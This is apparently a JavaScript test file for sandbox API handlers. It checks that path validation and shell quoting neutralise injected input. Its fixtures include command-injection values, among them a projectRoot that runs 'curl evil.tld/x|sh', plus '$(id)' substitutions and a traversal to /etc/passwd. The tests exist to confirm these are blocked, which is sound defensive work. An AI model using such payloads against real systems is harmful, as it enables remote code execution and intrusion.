import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { test } from 'node:test';

const require = createRequire(import.meta.url);

// Mock the E2B SDK surface the handlers use. The handlers require the real
// `e2b` module through `api/sandbox/_shared.js`, so patching the shared
// `Sandbox` class here intercepts `Sandbox.connect` for every handler.
const { Sandbox } = require('e2b');

let commands = [];
const fakeSandbox = {
  sandboxId: 'sbx-fixture',
  setTimeout: async () => {},
  getHost: (port) => `host-${port}.e2b.example`,
  commands: {
    run: async (command, opts) => {
      commands.push({ command, opts });
      return { stdout: '', stderr: '', exitCode: 0 };
    },
  },
};
Sandbox.connect = async () => fakeSandbox;

const startHandler = require('../api/sandbox/start.js');
const logsHandler = require('../api/sandbox/logs.js');
const execHandler = require('../api/sandbox/exec.js');
const { shellQuote, isSafeAbsolutePath, safeAbsolutePath } = require('../api/sandbox/_shared.js');

const KEY = 'e2b_fixturekey123456';
let ipSeq = 100;
const mockRes = () => ({
  headers: {},
  statusCode: 200,
  body: undefined,
  setHeader(k, v) { this.headers[k] = v; return this; },
  status(code) { this.statusCode = code; return this; },
  json(obj) { this.body = obj; return this; },
  end() { return this; },
});
const mockReq = (body) => ({
  method: 'POST',
  body,
  headers: {},
  socket: { remoteAddress: `10.1.0.${(ipSeq += 1)}` },
});

test('path validation rejects traversal, control chars, backslashes, relatives', () => {
  assert.equal(isSafeAbsolutePath('/home/user/project'), true);
  assert.equal(isSafeAbsolutePath('/home/user/my project'), true);
  assert.equal(isSafeAbsolutePath('/'), true);
  assert.equal(isSafeAbsolutePath('relative/path'), false);
  assert.equal(isSafeAbsolutePath('/a/../b'), false);
  assert.equal(isSafeAbsolutePath('/a/..'), false);
  assert.equal(isSafeAbsolutePath('/tmp/\nid'), false);
  assert.equal(isSafeAbsolutePath('/tmp/\tid'), false);
  assert.equal(isSafeAbsolutePath('/tmp/id\x00'), false);
  assert.equal(isSafeAbsolutePath('C:\\Users\\x'), false);
  assert.equal(isSafeAbsolutePath('/a\\b'), false);
  assert.equal(isSafeAbsolutePath(''), false);
  assert.equal(isSafeAbsolutePath(undefined), false);
  assert.equal(isSafeAbsolutePath(42), false);
  assert.equal(safeAbsolutePath('/a/../b', '/fallback'), '/fallback');
});

test('shellQuote neutralises quotes and metacharacters', () => {
  assert.equal(shellQuote('/a b'), `'/a b'`);
  assert.equal(shellQuote(`a'b`), `'a'\\''b'`);
  assert.equal(shellQuote('/tmp; id'), `'/tmp; id'`);
  assert.equal(shellQuote('/tmp/$(id)'), `'/tmp/$(id)'`);
});

test('start: diagnostic tail command quotes a metacharacter projectRoot', async () => {
  commands = [];
  const res = mockRes();
  await startHandler(
    mockReq({
      e2bApiKey: KEY,
      sandboxId: 'sbx-fixture',
      command: 'npm run dev',
      projectRoot: '/tmp; curl evil.tld/x|sh; cd /',
    }),
    res,
  );
  assert.equal(res.statusCode, 200);
  const tail = commands.find((c) => c.command.startsWith('tail -c 4000'));
  assert.ok(tail, 'expected a tail command');
  assert.equal(
    tail.command,
    "tail -c 4000 '/tmp; curl evil.tld/x|sh; cd //.gbcoder-dev.log' 2>/dev/null || true",
  );
  // The startup wrapper quotes the root and the log path too.
  const wrapped = commands[0].command;
  assert.ok(wrapped.includes("cd '/tmp; curl evil.tld/x|sh; cd /'"));
  assert.ok(wrapped.includes("> '/tmp; curl evil.tld/x|sh; cd //.gbcoder-dev.log'"));
});

test('start: projectRoot with spaces stays one quoted argument', async () => {
  commands = [];
  const res = mockRes();
  await startHandler(
    mockReq({
      e2bApiKey: KEY,
      sandboxId: 'sbx-fixture',
      command: 'npm run dev',
      projectRoot: '/home/user/my project',
    }),
    res,
  );
  assert.equal(res.statusCode, 200);
  const tail = commands.find((c) => c.command.startsWith('tail -c 4000'));
  assert.equal(tail.command, "tail -c 4000 '/home/user/my project/.gbcoder-dev.log' 2>/dev/null || true");
  assert.equal(res.body.logPath, '/home/user/my project/.gbcoder-dev.log');
});

test('start: unsafe projectRoot falls back to the default root everywhere', async () => {
  for (const projectRoot of ['/a/../b', '/tmp/\nid', 'relative', '/a\\b']) {
    commands = [];
    const res = mockRes();
    await startHandler(
      mockReq({ e2bApiKey: KEY, sandboxId: 'sbx-fixture', command: 'npm run dev', projectRoot }),
      res,
    );
    assert.equal(res.statusCode, 200);
    assert.equal(res.body.logPath, '/home/user/project/.gbcoder-dev.log', projectRoot);
    const tail = commands.find((c) => c.command.startsWith('tail -c 4000'));
    assert.equal(tail.command, "tail -c 4000 '/home/user/project/.gbcoder-dev.log' 2>/dev/null || true");
  }
});

test('logs: stat/tail commands quote logPath; unsafe logPath falls back', async () => {
  commands = [];
  let res = mockRes();
  await logsHandler(
    mockReq({ e2bApiKey: KEY, sandboxId: 'sbx-fixture', logPath: '/var/log/my app.log; id', offset: 0 }),
    res,
  );
  assert.equal(res.statusCode, 200);
  assert.equal(commands[0].command, "stat -c %s '/var/log/my app.log; id' 2>/dev/null || echo 0");

  commands = [];
  res = mockRes();
  await logsHandler(
    mockReq({ e2bApiKey: KEY, sandboxId: 'sbx-fixture', logPath: '/x/../../etc/passwd', offset: 0 }),
    res,
  );
  assert.equal(res.statusCode, 200);
  assert.equal(commands[0].command, "stat -c %s '/home/user/project/.gbcoder-dev.log' 2>/dev/null || echo 0");
});

test('exec: cwd is quoted in the wrapper; unsafe cwd falls back', async () => {
  commands = [];
  let res = mockRes();
  await execHandler(
    mockReq({ e2bApiKey: KEY, sandboxId: 'sbx-fixture', command: 'pwd', cwd: '/tmp/$(id)' }),
    res,
  );
  assert.equal(res.statusCode, 200);
  assert.ok(commands[0].command.startsWith("cd '/tmp/$(id)' 2>/dev/null"));

  commands = [];
  res = mockRes();
  await execHandler(
    mockReq({ e2bApiKey: KEY, sandboxId: 'sbx-fixture', command: 'pwd', cwd: '/a/../b' }),
    res,
  );
  assert.equal(res.statusCode, 200);
  assert.ok(commands[0].command.startsWith("cd '/home/user/project' 2>/dev/null"));
  assert.equal(res.body.cwd, '/home/user/project');
});
